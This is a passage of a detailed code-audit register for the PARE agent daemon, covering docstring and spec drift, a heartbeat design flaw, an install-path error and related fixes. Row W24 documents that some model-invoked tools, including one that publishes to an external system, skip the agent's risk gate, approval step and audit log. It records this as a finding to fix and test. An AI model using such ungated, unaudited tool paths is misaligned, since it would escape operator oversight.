| W19 | **THE HEARTBEAT PUBLISHES ONE `active_slug` FOR A DAEMON EXPLICITLY DESIGNED TO SERVE SEVERAL PROJECTS AT ONCE, AND THE FIELD IT READS IS LAST-WRITER-WINS.** `pare/agent.py:315` sends `active_slug=self._active_slug()` in the heartbeat; `_active_slug` (`:322-336`) derives it from one value — `:329` `db_path = getattr(stores, "last_db_path", None) if stores else None`. `last_db_path` is a plain instance attribute (`pare/capture_store.py:35`), assigned on EVERY resolution by EVERY channel at `:60` `self.last_db_path = db_path`. **THE CONTRAST IS THE DIAGNOSTIC, and it is fourteen lines away in the same file:** `pare/agent.py:76-80` makes the per-turn store a `ContextVar` and says why in its own words — "A ContextVar (not an instance attr) so concurrent channels on the one daemon never see each other's store." So the STORE is deliberately per-channel while the PROJECT IDENTITY, which answers the same "whose turn is this" question, is deliberately global. One of the two models must be wrong for a multi-project daemon, and the module docstring says multi-project is the designed-for case: `pare/capture_store.py:3-4` — "The daemon is one long-lived process that many CLI launches attach to. Each launch stamps its os.getcwd() onto every message." CONSEQUENCE: with channels attached from projects P1 and P2, the heartbeat reports whichever had a turn most recently, so an operator reading a status surface cannot distinguish "the daemon serves P2" from "the daemon serves P1 and P2, and P2 went last." **RULE 19 CHECKED AND DOES NOT COVER IT:** `_active_slug`'s docstring (`:323-327`) does say "Best-effort by design" — but the reasoning it gives is about a different risk entirely: "a daemon serving no project is a different fact from a dead daemon, and must not be reported as one," which justifies returning `None` rather than justifying ambiguity among SEVERAL live projects. An accepted risk is only accepted for the thing the rationale actually addresses. Third instance of this shape (X8, Q12, here). MITIGATIONS, so the severity is auditable: the value is honestly named (it IS the most recently served project), it is operator-facing status rather than an input to any decision, `_active_slug` is wrapped in `try/except Exception → None` (`:333-336`) so it cannot break the beat, and the common deployment is one project at a time. Hence **Low** — an ambiguous report, not a wrong action. NOT CLAIMED: whether any consumer of the beat treats `active_slug` as authoritative; `tests/test_heartbeat.py:50` pins only that the beat carries a boot id and the slug, and the multi-project case is unpinned. Step 3c; found by synthesis — the reviewer's Q6 marked the `resolve_db_path` and ContextVar docstrings CORRECT (both are) without testing the field the heartbeat actually reads. **CROSS-REFERENCE ADDED 2026-11-27 (T7): W19 IS UNCHANGED, but one sentence of its reasoning turned out to describe an intent the code does not implement.** The paragraph above argues that `_active_slug`'s "Best-effort by design" rationale "justifies returning `None` rather than justifying ambiguity among SEVERAL live projects" — which took for granted that the no-project case DOES return `None`. **W27 measured it and it does not**: outside a project `last_db_path` holds the xdg_state fallback, so a slug is derived from PARE's own state directory and returned. That also defeats W19's FIRST mitigation ("the value is honestly named"), which is why W27 rates Medium while this stays Low. W19's own finding — one global last-writer-wins field answering a per-channel question — is untouched by that and stands as filed. **FIXED 2026-11-28 in `6ac830b`, ADDITIVELY.** `active_slug` is unchanged, because this row is right that it is honestly named and because nothing establishes whether a consumer reads it; the new `active_slugs` answers the question the single field cannot. Fed by a new public `CaptureStoreManager.project_db_paths()`, which returns PROJECT paths only — it reuses the `_project_paths` set that Q12's ceiling already maintained, so it cannot report the per-channel fallback stores that name PARE's own state directory, which is exactly the mistake W27 was. Sorted, so a status surface does not reorder between beats (`_cache` order is LRU and would). Degradation is deliberate and pinned: absent `active_slugs` yields `[active_slug]` rather than `[]`, so a reader can always use the new field and never special-cases the old shape, and `None` does not become `[None]`, which a surface would render as a project named "None". `_active_slugs` is wrapped like `_active_slug` and for the same reason — the beat runs inside the worker sweep loop — and uses `read_slug`, not `read_or_create_slug`, so observing cannot create state. **TWO FAILURES WORTH RECORDING.** (1) Widening `beat()`'s signature broke a TEST DOUBLE that did not accept the new kwarg, and the resulting `TypeError` was swallowed by `agent.py`'s belt-and-braces `except`, so the beat silently never happened and the only symptom was an `IndexError` in an unrelated assertion. That is this register's own cross-package lesson arriving inside one repo. It also means **a misspelled kwarg at the real call site would kill the heartbeat permanently with only a logged warning** — the guard is deliberate (a bug in the beat must not stop worker probing) but it converts a signature mismatch into a silent outage; noted at the double, not filed, since nothing is wrong with the guard. (2) TWO successive versions of the degradation test were VACUOUS — first `assert beat(...) is not None`, then a string-match against the rendered JSON with the escaping wrong — and both passed against the mutant. This file already had a `_payload()` helper that parses the content properly, which both attempts should have used. | `pare/agent.py:315,322-336` (+ `pare/capture_store.py:35,60`) vs `pare/agent.py:76-80` | Low |
| W20 | **THE KIOSK INSTALL STEP POINTS AT A DIRECTORY NAMED AFTER THE HOST INSTEAD OF THE CHECKOUT, IN THE ONE DOCUMENT ITS SIBLING TELLS THE OPERATOR TO FOLLOW INSTEAD.** `bench/KIOSK-UBUNTU.md:88-90`, under the heading `## 4. Install the unit`, is `sudo install -m 644 ~/pare-bench/systemd/pare-bench-kiosk.service /etc/systemd/system/pare-bench-kiosk.service`. `bench/INSTALL.md:51` defines where the checkout actually goes — `git clone https://github.com/EdibleTuber/PARE.git ~/PARE` — and the unit lives at `bench/systemd/pare-bench-kiosk.service` in that tree, so the correct path is `~/PARE/bench/systemd/...`. **The written path is wrong on two counts:** the root is `~/pare-bench` rather than `~/PARE`, and the `bench/` segment is missing. **`pare-bench` is the Pi's HOSTNAME, not a directory** — `workers.yaml:113` is the live config comment "Networked hardware worker on pare-bench (100.97.133.126)". MEASURED: no `pare-bench` tree exists anywhere on this disk (`ls -d /mnt/secondary/projects/pare-bench*` → No such file or directory); whether one exists on the Pi is a Pi measurement and is NOT claimed, but it cannot be the tree INSTALL.md just told the operator to create. **WHAT MAKES IT WORTH FILING IS THE HAND-OFF, NOT THE TYPO.** `bench/INSTALL.md:139-140` sends the operator here in bold — "**Follow `KIOSK-UBUNTU.md` instead of copying the unit straight in.**" — and `:140-143` gives the reason in the author's own words: "**I had no access to the Pi and could not test any of it**, so that file proves one layer at a time — a failure tells you which layer instead of leaving you with a blank screen and four candidates." The document exists BECAUSE it could not be tested, and the untested step is the one that fails. The stated method (prove one layer at a time) is sound; it was never run. **REDUNDANT AS WELL AS BROKEN, which caps the severity:** `scripts/bench_deploy.sh:30-31` already installs both units from the repo — `"bench/systemd/pare-bench-kiosk.service:$UNIT_DIR/pare-bench-kiosk.service"` — and `bench/INSTALL.md:53-54` runs that script. An operator who followed INSTALL.md already HAS the kiosk unit installed correctly before reaching this step. So the failure is `install: cannot stat ...: No such file or directory` on a step that was unnecessary: loud, local, and cheap to reverse. Hence **Low**, not Medium. **SECOND SITE IN THE SAME DOCUMENT, filed here rather than separately because its consequence is near-nil and the register should not carry a row for it alone:** `bench/KIOSK-UBUNTU.md:71` says "The unit runs `setterm --blank 0 --powersave off`" while `bench/systemd/pare-bench-kiosk.service:58` is `ExecStartPre=-/usr/bin/setterm --blank 0 --powersave off --cursor off`. The quoted command is a subset of the real one, so the paragraph's point about tty blanking is correct and only the cursor flag is unmentioned. **WRONG WHEN WRITTEN, not drift** — `git log -S` puts the doc sentence and the unit's `--cursor off` in the SAME commit, `8263b50` ("fix(bench): Ubuntu Server has no X — cage kiosk, and stop guessing at tailscale"). Second instance of the wrong-when-written mechanism W13 established, and the reviewer mislabelled it ("This is not a false claim") — a claim that the unit runs X, where the unit runs X plus Y, is false about the unit even when harmless. FIX SHAPE (stop the clock): do not re-spell the path and do not re-quote the flags. Both sites are prose copies of facts the repo already holds — delete the manual `install` block and point at `./scripts/bench_deploy.sh`, which is the tested path and the one INSTALL.md already runs; and for `:71`, name the unit and the directive rather than transcribing its argv, since a quoted command line rots on the next flag added. Step 6d; both found by the reviewer, the hand-off, the hostname and the same-commit provenance added by synthesis. | `bench/KIOSK-UBUNTU.md:88-90` (vs `bench/INSTALL.md:51,139-143`, `scripts/bench_deploy.sh:30-31`) + `bench/KIOSK-UBUNTU.md:71` (vs `bench/systemd/pare-bench-kiosk.service:58`) | Low |
| W21 | **THE SPEC'S AUDIT-ENTRY FIELD LIST IS PART UNBUILT AND PART SELF-CONTRADICTORY: ONE FIELD NAMES A MECHANISM THE SAME SPEC EXPLICITLY DISCLAIMS FOUR SECTIONS LATER.** `specs/2026-05-12-pare-v1-design.md:233` opens "Per-tool audit log entry (agent-side) **includes**:" and lists 18 fields (`:234-242`). MEASURED against the implementation: `AuditEntry` (`agent_core/workers/types.py`) has **16 fields**, and **six of the specified ones are absent** — `mcp_protocol_version`, `taint_propagation`, `args_redacted`, `findings_ref`, `session_id`, `session_epoch` (derived by iterating `AuditEntry.model_fields` against the spec list, not read off by eye). **THE SHARPEST OF THE SIX IS `taint_propagation`, BECAUSE ITS ABSENCE IS CORRECT AND THE SPEC IS WHAT IS WRONG.** `:242` (§4.10.1, last paragraph) states the design's limits in its own words: "No HMAC, no side-index, no substring matching, **no taint propagation**, no guardrail model" — an explicit, reasoned exclusion, calibrated to the §1 benign threat model. Yet `:236` lists `taint_propagation` (if any) as an audit field, and **`:395`, in the apk_re_agents section, asserts the mechanism as live behaviour**: "Taint propagation (§4.5/§4.10) raises the tier of any subsequent tool call whose args derive from these fields. Structured fields ... are not tainted; free-form fields are." **`:395` cites §4.10 as its authority and §4.10 denies it.** MEASURED: `grep -rniE taint` over `pare/` and the whole installed `agent_core/` returns **zero hits**, so the code follows the correct half. **DEMONSTRATED CONSEQUENCE, which is why this is filed rather than noted:** it misled this audit. Synthesis found `:395` while walking the apk_re_agents trust boundary, confirmed taint propagation exists nowhere in either tree, and was drafting it as a specified-and-not-built finding of the X8 class — until reading `:242` reversed it. A reader who reaches §5.4 or §4.9 before §4.10.1 concludes a tier-escalation mechanism protects apk findings. None does, and none is supposed to. **CREDIT WHERE THE SPEC WAS FOLLOWED, which makes the silent omissions worse rather than better:** `:241` marks `recipe_id` and `parent_call_id` as "slots reserved for v1.x recipes; **nullable in v1**" — and both ARE present in `AuditEntry`. So where the spec was explicit about deferring a field, the field exists as specified. The four undisclaimed absences (`mcp_protocol_version`, `findings_ref`, `session_id`, `session_epoch`) carry no such note anywhere in the spec: they are not deferred, they are simply missing. `args_redacted` is the fifth and is **already filed as W17** (the field is `args`, and the "PARE-controlled redaction" the docstring promises exists nowhere) — not re-filed here. **RULE 19 CHECKED, ITEM BY ITEM:** `taint_propagation` IS disclaimed, so its absence is not a finding — the spec's two other mentions of it are. `recipe_id`/`parent_call_id` ARE deferred and ARE present. The remaining four are specified without qualification and absent, which is specified-and-not-built, not accepted-and-documented. **WHY 7c-iii DID NOT SEE IT, stated rather than implied:** that step walked the audit log and produced S5, W16 and W17, but its brief asked what one row HOLDS (Q3: enumerate the fields of one audit row and say where each value originates) — a question answered completely from `AuditEntry` itself. It never compared that set against the spec's. Field provenance and field completeness are different axes over the same type; rule 29. FIX SHAPE (stop the clock): the four absent fields are a build-or-drop decision, not an audit finding to re-word. For the contradiction, delete `taint_propagation` from `:236` and rewrite `:395` to say what actually protects apk findings, because §4.10.1's exclusion list is the deliberate statement and the other two mentions are the drift. Better still, make `:395`'s section cite the enforcement points by number rather than restating them, since a restatement is what diverged. apk_re_agents step; found by synthesis, and the reviewer's five findings did not include it. | `specs/2026-05-12-pare-v1-design.md:233-242,395` (vs `agent_core/workers/types.py` `AuditEntry`) | Low |
| W22 | **A COMMENT CALLS A STATE "NOT REACHABLE TODAY" AND THE MECHANISM IT CITES DOES NOT ESTABLISH THAT — THE DAEMON IT NAMES EXPLICITLY KEEPS SERVING WHEN THE STEP IT RELIES ON RAISES.** `pare/commands/worker.py:105-115` guards `mgr is None` and explains itself at `:107-112`: "`requires=("worker_manager",)` only proves the attribute exists at boot; `setup()` binds it to None and `astartup()` replaces it with the real manager. **Not reachable today (the daemon binds with `start_serving=False` and awaits `astartup()` before accepting)**, but `health.py` and `_frida.py` both guard this..." **THE PREMISE IS TRUE AND THE INFERENCE IS INVALID.** MEASURED: `agent_core/daemon.py:62-67` does pass `start_serving=False`, and `:69` does `await self.agent.astartup()` before `serve_forever()` at `:78` — so far the comment is right, and L8/L10 of this task's leads are confirmed by it. But `:68-75` wraps that await in `try: ... except Exception:` whose own comment reads "A raising `astartup` would exit the process, and systemd's `Restart=on-failure` would respawn it every `RestartSec`, spawning worker subprocesses each cycle. **Log and serve degraded instead.**" It logs and falls through to `serve_forever()`. **Awaiting `astartup()` before accepting does not mean `astartup()` SUCCEEDED before accepting**, so the stated mechanism cannot carry the conclusion. **THE CONCLUSION NEVERTHELESS HOLDS TODAY, FOR A REASON THE COMMENT DOES NOT GIVE — stated explicitly because the distinction is the finding.** `astartup()`'s first statement is `pare/agent.py:244-245` `self.worker_manager = WorkerManager(self.worker_registry, self.tool_pool, self.tool_executor)`, so `worker_manager` stays at the `:192` sentinel `None` only if that line raises. Both arguments are plain attributes assigned in `setup()`, not lazy properties (`:176` `self.worker_registry = registry`, `:205` `self.tool_pool = RiskAwareToolPool(...)`) — verified by grepping for `@property` in the file, which returns one at `:150` for neither of them. `WorkerManager.__init__` raises `TypeError` only when `tool_pool` lacks `emit_lifecycle` (`agent_core/workers/manager.py`), and `:205` supplies a `RiskAwareToolPool`, which has it. **So the state is unreachable because nothing in that statement can raise given `:205` — not because the daemon awaits astartup.** A failure at `:246` `load_autoload()` leaves `worker_manager` already assigned, so it does not produce this state either. **WHY IT IS FILED RATHER THAN NOTED, i.e. the consequence of the wrong reason being the recorded one.** (1) "Not reachable today" invites deleting the guard, and the guard is correct. (2) The real protection is unstated, so it has no tripwire: change `:205`'s pool type, or add any statement to `astartup()` ahead of `:244` that can raise, and the conclusion silently becomes false while the comment's reasoning still reads as valid — `daemon.py:70` will catch it and serve. (3) **If it did become reachable, the operator's primary diagnostic would go SILENT rather than report it:** `pare/commands/health.py:36-38` is `mgr = getattr(ctx.agent, "worker_manager", None)` / `if mgr is not None:` / `lines.extend(_worker_lines(mgr.status()))` **with no else branch**, so health would print `agent`, `model`, `inference`, `vault`, `apk_re_agents` and the ArcticBase and artifact-root lines, and simply omit the worker section — indistinguishable from a deployment that declares no workers. `worker.py` is the one of the three guards that says something; the one an operator runs first says nothing. Folded in here rather than given its own row, since both follow from the same misconception. **AND THE COMMENT OMITS THE CASE THAT IS ACTUALLY REACHABLE**, which the sibling it cites states plainly: `pare/commands/_frida.py:29` — "(agent) have a `tool_pool` but no `worker_manager`" — i.e. tests that construct a bare agent. `worker.py:107-112` discusses only the daemon path and concludes the guard is vestigial; `_frida.py` records the live reason all three guards earn their place. FIX SHAPE (stop the clock): drop the reachability verdict, which is the part that rots, and state the invariant instead — "`worker_manager` is None until `astartup()` assigns it; `daemon.py` serves even if `astartup()` raises, so any code reachable from a connection must tolerate None" — which stays true however `:205` or `astartup()` change, and name the test-agent case as the live one. Separately, give `health.py:37` an else that reports the manager's absence. **NOT A LIVE DEFECT: no reachable runtime condition produces this state today, and all three guards are present and correct.** Found by synthesis while adjudicating T1 leads L8/L10 of the agent.py recovery sub-audit — the leads' own claims about astartup ordering are CONFIRMED, and verifying them is what exposed the `except Exception` two lines away. | `pare/commands/worker.py:107-112` (vs `agent_core/daemon.py:68-75`, `pare/agent.py:192,205,244-245`); sibling site `pare/commands/health.py:36-38` | Low |
| W23 | **A DOCSTRING NAMES "RECORDS VANISH WITH NO COUNTER BUMP AND NO MESSAGE" AS THE BUG IT FIXED, AND ONE OF ITS OWN THREE RETURN PATHS PRODUCES EXACTLY THAT.** `pare/agent.py:402-413`, `_drain_pane_activity_queue`: "ashutdown cancelling that task outright -- no drain, no log -- was the bug: up to `_PANE_ACTIVITY_QUEUE_MAXSIZE` already-accepted records would vanish with no counter bump and no message... If the window expires with records still queued, **count and log them here instead (req. 5)**: the operator loses the tail of the log on a slow shutdown, but is told so rather than finding out never." **MEASURED, every return path walked:** `:417` `if queue_ is None or task is None or task.done(): return` — **loses queued records, counts nothing, logs nothing**; `:425` `await asyncio.wait_for(queue_.join(), timeout=timeout)` returning normally — loses nothing; `:426-436` the `asyncio.TimeoutError` branch — loses records, `:432` `self.pane_activity_drops += dropped`, `:433-436` `logger.warning` with the count, the window and the backlog at entry. So the promise holds on the timeout path and fails on the early return, and the failure mode is verbatim the one the docstring calls the bug. **NOT REACHABLE TODAY, and the reachability analysis is the finding's main content.** `task.done()` is the only clause that can be true with records still queued (`task is None` implies nothing was ever enqueued, since `handle_other` calls `_ensure_pane_activity_worker` at `:541` before `put_nowait` at `:543`, and `_ensure` is SYNC — `def`, not `async def` — so its check-then-create at `:447-449` cannot interleave with the event loop and always leaves a live task behind an enqueue). And the consumer can only die by cancellation: `_pane_activity_worker:470-485` is `while True:` with `except Exception:` around the write, and `CancelledError` derives from `BaseException`, so every non-cancellation error is counted at `:480` and logged at `:481` without ending the loop. Cancellation at shutdown happens at `:369-373`, **after** the drain at `:368`. So no runtime condition reaches it; it needs a code change first. **WHY IT IS FILED ANYWAY, and the strongest reason is that the OBVIOUS FIX IS THE WRONG ONE.** A reader who spots the asymmetry will delete the `task.done()` clause so the drain always runs — and that is defensible, because `:425` is wrapped in `asyncio.wait_for(..., timeout=timeout)`, so a dead consumer that never calls `task_done()` cannot hang it; it waits the full window and then counts. But it buys correct accounting with 5 seconds of shutdown delay on every path where the consumer is already gone, which on a systemd stop is 5s closer to `SIGKILL`. **The right fix is to count and log in the early-return branch** — same information the timeout path gives, at no cost — which no reader will choose while the code looks like a deliberate fast path. Second reason: nothing tests this path, so there is no tripwire if a future change makes `task.done()` reachable with a non-empty queue. **CORROBORATED INDEPENDENTLY.** Synthesis found `:417` while verifying T2's leads and withheld it from the brief, asking only that the reviewer walk every return path and name any where the promise fails. It found the same path unprompted, produced an identical loses/counted/logged table for all three, and independently established that only cancellation kills the consumer. Two separate analyses of the same code agreeing is the strongest evidence this register carries for a non-reachable finding. **RULE 19 CHECKED:** the docstring documents the TIMEOUT path's accepted cost ("the operator loses the tail of the log on a slow shutdown") and accepts nothing about the early return, which it does not mention. Specified-and-not-done, not accepted-and-documented. A1 is filed across `:349-386` + `:402-437` and is NOT this: A1 is `ashutdown`'s missing `except` between `try` and `finally`, a different defect in the same span, and it is cited here only to record that the overlap was checked. T2 of the agent.py recovery sub-audit; reviewer's F1, confirmed and re-grounded. | `pare/agent.py:417` (vs its own docstring `:402-413`; cf. `:426-436`, `:447-449`, `:470-485`, `:541-543`) | Low |
| W24 | **THE CHAT PATH'S DOCSTRING GIVES A BLANKET SECURITY ASSURANCE AND NAMES A CHAIN THAT DOES NOT EXIST FOR THREE OF PARE'S TOOLS — ONE OF WHICH WRITES TO AN EXTERNAL SYSTEM, LIVE ON THIS HOST, WITH NO AUDIT ROW.** `pare/agent.py:571-573`, in `handle_chat` — the method that runs tools when the model calls them: "**Risk gating and operator approval happen transparently inside `tool_executor.run` -> `tool_pool.call_tool`** (the daemon's read loop resolves the approval future while we're parked on the await)." **MEASURED: `tool_executor.run` NEVER REACHES `tool_pool.call_tool` FOR A DECLARATIVE TOOL.** `ToolExecutor.run` (`agent_core/tools/executor.py`) is, in its entirety, a lookup then `return await tool.run(arguments, ctx)`, wrapped in `except Exception` — **no pool, no gate, no approval, no audit entry**. The cited chain exists only because a WORKER tool's `tool` object is a `_DynamicTool` whose own `run` calls `risk_pool.call_tool`; the gate itself is `agent_core/workers/risk_pool.py:513` `if effective in ("high", "critical"):`. PARE's **declarative** tools have no such wrapper, so for every one of them the chain terminates at the tool's own `run`. **THERE ARE FIVE, NOT THREE, AND THEY COME FROM TWO PLACES — corrected 2026-11-27 after the T4 dispatch caught synthesis asserting three from an earlier note instead of re-reading.** `pare/agent.py:87` is the class-level `tools = [ReadVaultDoc, SearchCapture, ReadCapture]`, and `register_tools` (`:220-236`, docstring "Declarative tools only") appends **two more** conditionally: `StaticAnalyze` when `enable_apk_re_agents` (`:230`) and `PublishFinding` when `arcticbase_url` is set (`:235`). So the ungated set is `read_vault_doc`, `search_capture`, `read_capture`, `static_analyze` and `publish_finding` — and `register_tools` accounts for only the last two, which is why reading it alone undercounts. The error made the finding NARROWER than the truth, not wider. **THE CONSEQUENCE IS NOT HYPOTHETICAL AND IT IS WHY THIS IS MEDIUM RATHER THAN LOW.** `PublishFinding.run` (`pare/tools/publish_finding.py:56`) constructs `ArcticBaseClient(config.arcticbase_url)` at `:78` and calls `client.ensure_workbench(slug, slug)` at `:80` and `client.publish_report(slug, title, markdown)` at `:81` — **mutating writes into an external system**, performed on the model's instruction. It is registered whenever `arcticbase_url` is non-empty (`pare/agent.py:231-235`), and **D2 measured the live daemon's environment setting exactly two `PARE_*` keys, one of them `PARE_ARCTICBASE_URL`** — so on the audited host this tool IS registered, IS reachable from `handle_chat`, and its external writes produce **no `AuditEntry` at all**, because audit rows are written inside the pool the call never enters. There is no gate to stop it and no trail **in PARE's audit log** of what it published. **PRECISION CORRECTED 2026-11-27, when the open lead this row defers to was finally run against the spec: "no trail of what it published" was too strong.** `specs/2026-09-06-arcticbase-artifacts-design.md:399-400` states that ArcticBase keeps its own `audit.jsonl` and that it and "PARE's dispatch rows are separate records, and nothing joins them" — so a trail plausibly exists on the FAR SIDE of the write, and what PARE lacks is the ability to join it rather than the record itself. **Unverified from this repo**, since ArcticBase is a separate system and only its client (`pare/arcticbase.py`) lives here; the correction rests on the spec's own sentence, not on a measurement. **This finding is UNCHANGED** — the defect is the docstring's false description of the chain, and the PARE-side absence of an `AuditEntry` is measured and stands. **WHAT IS *NOT* BEING FILED HERE, stated so the finding is not read as broader than it is.** Whether declarative tools SHOULD be gated is a separate question and plausibly settled the other way: §4.10's enforcement point 3 scopes HITL gates to operator-destructive operations, and publishing a report is the tool's whole purpose, so gating it would be perverse. `publish_finding` also carries its own internal guard (`:15` "the client refuses executable kinds too; this is the second lock on the same door"). **The defect is the DOCSTRING's blanket assurance, not the design it misdescribes.** The absent audit row is named above as the consequence that makes the misdescription costly, not as a second finding; it belongs to the ungated/unaudited-declarative-tools question recorded as an open lead in `established_context.md` and still unexamined against its own spec. **WHY IT RATES ABOVE W16 AND W17, the register's other false-assurance rows (both Low).** Those mislead a reader about an audit log's LAYOUT and about a redaction, with no live mutation behind either. This one sits in the docstring of the primary model-facing path, asserts a property three tools do not have, and the thing it conceals is a live external write with no audit trail — and concealment is the measurable harm: a reviewer auditing PARE's tool safety reads `handle_chat`, is told gating is transparent and automatic, and stops. **This audit's own history is the evidence**: the declarative-bypass fact had to be established twice from the executor's source (W21's apk step, and again here) because no docstring on the path says it. **PRECISION CORRECTED 2026-11-27 (T7): that last clause was too strong about the tool SET, though not about the bypass.** `pare/agent.py:88-89`, immediately under the `tools` list, is a comment reading "StaticAnalyze (apk_re_agents) and PublishFinding (ArcticBase) are appended in register_tools() only when their backend is configured — see setup()" — so the five-tool membership IS documented at the declaration site, two lines below where synthesis stopped reading when it first undercounted. What no docstring on the path states is that these tools are neither gated nor audited, which is this finding and is unchanged. FIX SHAPE (stop the clock): say which tools the chain covers rather than asserting it universally — "worker tools are gated in `_DynamicTool.run` -> `tool_pool.call_tool`; the three declarative tools dispatch directly and are neither gated nor audited" — which stays true as tools are added, and name the enforcement point by section rather than restating the mechanism, since the restatement is what drifted. The same docstring's own neighbours show both failure modes: its `daemon.py:128-129` citation is still EXACT, while its `agent_core/agent.py:147` citation is **W9's fifth site** and now names the opposite of what it claims. T4 of the agent.py recovery sub-audit; found by synthesis before dispatch. **FIXED 2026-11-27 in `90e172a` (medium round 4, with W27).** Every fact re-verified first-hand before rewriting: `ToolExecutor.run` read from the installed library is a lookup then `await tool.run(arguments, ctx)` inside `except Exception`, with no pool, gate, approval or audit; and the set is FIVE (`tools = [ReadVaultDoc, SearchCapture, ReadCapture]` plus `StaticAnalyze` and `PublishFinding` appended conditionally). **THIS ROW'S OWN PRESCRIBED REPLACEMENT TEXT WAS NOT TRANSCRIBED, because it carries the error the row itself corrected:** it offers the wording "the three declarative tools dispatch directly and are neither gated nor audited" -- three, in a row whose body corrects the count to five. Put in a docstring verbatim it would have re-shipped the undercount as the fix. The docstring instead carries NO COUNT at all and splits by REGISTRATION KIND (worker tools via `_DynamicTool.run` -> `tool_pool.call_tool`; declarative tools via `ToolExecutor.run`), which stays true as tools are added -- the row's own stop-the-clock instruction, applied to the row's own sentence. The enforcement point is CITED by section (spec §4.10 point 3) rather than restated, since the restatement is what drifted. **TWO CITATION CORRECTIONS found while verifying:** the spec is at `docs/superpowers/specs/2026-05-12-pare-v1-design.md`, NOT `specs/...` as this register has it in several rows including X8's; and §4.10 declares **FIVE** enforcement points, so X8's "`:250` lists it as defence 4 of 4" is wrong -- it is point 4 of five. **NO BEHAVIOURAL RED TEST EXISTS FOR THIS AND NONE WAS MANUFACTURED**, which is recorded rather than glossed: the defect was a sentence, and the code is unchanged. `tests/test_declarative_tools_are_ungated.py` (5 tests) instead PINS the facts the docstring asserts, so the prose cannot drift again silently -- the two-place assembly (as a relationship: configuring a backend must ADD to the set), and `ToolExecutor.run`'s source containing none of `call_tool`/`tool_pool`/`risk`/`approval`/`AuditEntry`. If gating is ever added, a test fails and names the docstring as the thing to update. | `pare/agent.py:571-573` (vs `agent_core/tools/executor.py` `ToolExecutor.run`, `agent_core/workers/risk_pool.py:513`, `pare/tools/publish_finding.py:56,78,80-81`, `pare/agent.py:220-236,231-235`) | **Medium** |
| W25 | **`handle_command`'S DOCSTRING ENUMERATES TWO OF THE TWELVE COMMANDS IT SERVES, AND THE TEN IT OMITS INCLUDE THE WORKER-LIFECYCLE AND HTTPS-INTERCEPT CONTROLS.** `pare/agent.py:560-561`: "Delegate to the framework command registry (serves `/hello`, `/health`, and the builtins `/help`, `/clear`, `/context`)." MEASURED against the registry's ACTUAL SERVED SET, which is larger than synthesis first measured — see the correction note at the end of this row — beginning with `pare/agent.py:90-96`, the PARE-side input (`commands = [Hello, Health, Snapshot, Devices, Ps, Apps, Sessions, Select, Attach, Detach, Mitm, Worker]`): **twelve** PARE command classes are registered. Each class's slash name was resolved by parsing `pare/commands/**.py` with `ast` and reading the `name` assignment **inside each ClassDef** — not by grepping the files, which collapses classes that share a file (`Ps`, `Apps` and `Sessions` all live in `frida_views.py` beside `Devices`, and `Attach`/`Detach` beside `Select`, so a per-file grep reports them all as `/devices` and `/select`; synthesis made exactly that error first and corrected it). All twelve resolved: `/hello`, `/health`, `/snapshot`, `/devices`, `/ps`, `/apps`, `/sessions`, `/select`, `/attach`, `/detach`, `/mitm`, `/worker`. **THE DOCSTRING NAMES TWO AND OMITS TEN:** `/snapshot`, `/devices`, `/ps`, `/apps`, `/sessions`, `/select`, `/attach`, `/detach`, `/mitm`, `/worker`. The omissions are not minor surface: `/worker` is the runtime worker lifecycle (load/unload, the surface S3 and W2/W3 concern) and `/mitm` controls an HTTPS-traffic interception daemon. A reader of the chat/command entry points concludes PARE adds two commands to the framework builtins. **THIS IS W13's SHAPE IN A THIRD FILE, and the register now has the full set of its variants:** W13 is a count ("ELEVEN tools") contradicted by its own enumeration in `workers.yaml:85-91`; W18 is an enumeration naming tools by names that do not exist, in `pare/prompts/system.md`; this is an enumeration that was COMPLETE WHEN WRITTEN and was never extended as the list grew. The inline comment at `:90-97` even records the growth in layers — "operator fast-path views", "operator fast-path actions", "HTTPS-traffic daemon control", "runtime worker lifecycle" — each a batch added after the docstring was accurate. Not a duplicate of either: different file, different list, different mechanism. **SCOPE CORRECTED 2026-11-27 BY THE T4 DISPATCH, WHICH COUNTED WHAT SYNTHESIS DID NOT.** I measured the PARE half only — 2 of 12 named, 10 omitted. The registry serves PARE commands AND framework builtins: `CommandRegistry.build` (`agent_core/commands/registry.py`) is `BUILTIN_COMMANDS + list(agent_command_classes)` filtered by `disabled`. MEASURED: `BUILTIN_COMMANDS` holds **13** (`/clear`, `/context`, `/help`, `/learnings`, `/model`, `/profile`, `/promote`, `/quit`, `/rate`, `/scratch`, `/status`, `/think`, `/wisdom`), and PARE's `disabled_builtins` (`pare/agent.py:102-104`) disables **none** of them — it holds TOOL names (`cat`, `head`, `tail`, `ls`, `grep`, `find`, `read_lines`), which is a separate namespace. **So 25 commands are served and the docstring names 5: 20 omitted, not 10.** **AND MY OWN FIX SHAPE WAS WRONG, which is the part worth keeping.** I wrote that the docstring "does the right thing for the framework half by saying 'the builtins' generically rather than naming them, which is why that clause has not rotted." It does not say it generically — it says "the builtins `/help`, `/clear`, `/context`", naming **3 of 13**. That clause has rotted exactly like the PARE half, and I credited it for a virtue it does not have because I never counted the builtins. FIX SHAPE (stop the clock): **delete both enumerations rather than extending them to 25**, which only resets the clock until the twenty-sixth command. The accurate and permanent statement is that it delegates every `CommandMessage` to `self.command_registry`, which serves the framework builtins plus the `commands` list at `:90` — pointing at both sources instead of copying either. T4 of the agent.py recovery sub-audit; lead P15 arrived marked `consistent`, and is not. Found by synthesis before dispatch. | `pare/agent.py:560-561` (vs `pare/agent.py:90-96` and the `name` attribute of each class in `pare/commands/`) | Low |
| W26 | **THE PUBLISH DOCSTRING ENUMERATES THE WORKBENCH OBJECT'S CONTENTS AND OMITS ONE FIELD; THE TEST'S DOCSTRING GETS IT RIGHT.** `pare/agent.py:871-872`: "The content is the descriptor's **eight fields as-is plus a retrieval command**" — which describes a 9-key object. MEASURED, the published object has **ten**: `:906` `content = dict(descriptor)` copies the descriptor's 8 keys, `:907` adds `retrieval`, and `:908` adds **`produced_at_project`**, which the docstring never mentions. `:909` then takes `title` from `produced_by` (not added to content, already in it). **THE "EIGHT FIELDS" HALF IS EXACTLY RIGHT and is worth recording, because it looks like the rotting-count class and is not.** `agent_core/workers/artifacts.py:27` defines `ARTIFACT_DESCRIPTOR_FIELDS` as **seven** (`host`, `path`, `size`, `sha256`, `hashed_at`, `media_type`, `drive_id`), and its own docstring says "All seven are required; none is optional. **The eighth field of the object that gets published, `produced_by`, is added by the daemon AFTER validation and never travels.**" `risk_pool.py:684-687` builds `ctx.artifact_descriptor` from exactly those seven plus `produced_by`, unconditionally — so 8 is the correct count of the descriptor, and only the two locally-added keys are at issue. A reviewer who "corrects" 8 to 7 or 10 has misread which object is being counted. **THE CODE AND THE TEST ARE BOTH 